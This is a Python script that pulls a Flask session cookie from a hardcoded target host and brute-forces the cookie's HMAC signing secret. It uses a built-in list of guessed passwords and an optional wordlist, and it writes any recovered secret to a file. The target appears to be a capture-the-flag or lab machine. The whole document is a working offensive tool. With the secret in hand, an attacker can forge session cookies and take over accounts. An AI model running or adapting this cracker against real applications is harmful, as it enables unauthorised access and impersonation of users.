#!/usr/bin/env python3
"""Crack Flask session secret from a captured cookie (itsdangerous format)."""
import base64, gzip, hashlib, hmac, sys, time, requests

T = "http://hardtest.51.79.220.125.nip.io"

def get_cookie():
    r = requests.get(T + "/captcha.png", timeout=10)
    return r.cookies.get("session")

def check(secret, cookie):
    try:
        payload, ts, sig = cookie.split(".")
    except ValueError:
        return False
    dk = hmac.new(secret, b"cookie-session", hashlib.sha1).digest()
    calc = base64.urlsafe_b64encode(
        hmac.new(dk, f"{payload}.{ts}".encode(), hashlib.sha1).digest()
    ).rstrip(b"=").decode()
    return hmac.compare_digest(calc, sig)

def main():
    cookie = get_cookie()
    print("[*] cookie:", cookie[:60] + "...")
    words = sys.argv[1] if len(sys.argv) > 1 else None
    builtins = """secret secretkey secret-key supersecret super-secret changeme
    password admin baramey baramey123 baramey-secret baramey_secret seller
    storefront settlement decoy flask dev development dev-secret dev-secret-key
    devkey key mysecret my-secret-key s3cr3t s3cr3t-k3y notsosecret topsecret
    letmein hunter2 qwerty 123456 password123 admin123 root toor test testing
    baramey-commerce barameycommerce Baramey BARAMEY portal seller-portal
    sellerportal protal baramey-protocol keyboard-cat keyboardcat
    your-secret-key change-me change_me changethis thisisasecret
    flask-secret flask_secret session sessionkey session-key cookie-session
    cookie_secret cookiesecret ctf vlab VL4B hardtest nip.io 51.79.220.125
    barameytrust baramey-trust trust-and-safety""".split()
    extra = ["baramey" + s for s in ["2026", "2025", "!", "123", "@123", "admin"]]
    extra += ["seller" + s for s in ["2026", "123", "!"]]
    candidates = builtins + extra

    t0 = time.time()
    for c in candidates:
        if check(c.encode(), cookie):
            print(f"[+] FLASK SECRET: {c!r}  ({time.time()-t0:.2f}s)")
            open("flask_secret.txt", "w").write(c)
            return
    print(f"[-] no hit in {len(candidates)} candidates ({time.time()-t0:.2f}s)")

    if words:
        n = 0
        t0 = time.time()
        opener = gzip.open if words.endswith(".gz") else open
        with opener(words, "rt", errors="ignore") as fh:
            for line in fh:
                w = line.rstrip("\n")
                if not w:
                    continue
                n += 1
                if check(w.encode(), cookie):
                    print(f"[+] FLASK SECRET: {w!r} after {n} words ({time.time()-t0:.1f}s)")
                    open("flask_secret.txt", "w").write(w)
                    return
                if n % 500000 == 0:
                    print(f"    ...{n} tested ({time.time()-t0:.0f}s)", flush=True)
        print(f"[-] exhausted {n} words ({time.time()-t0:.1f}s)")

if __name__ == "__main__":
    main()
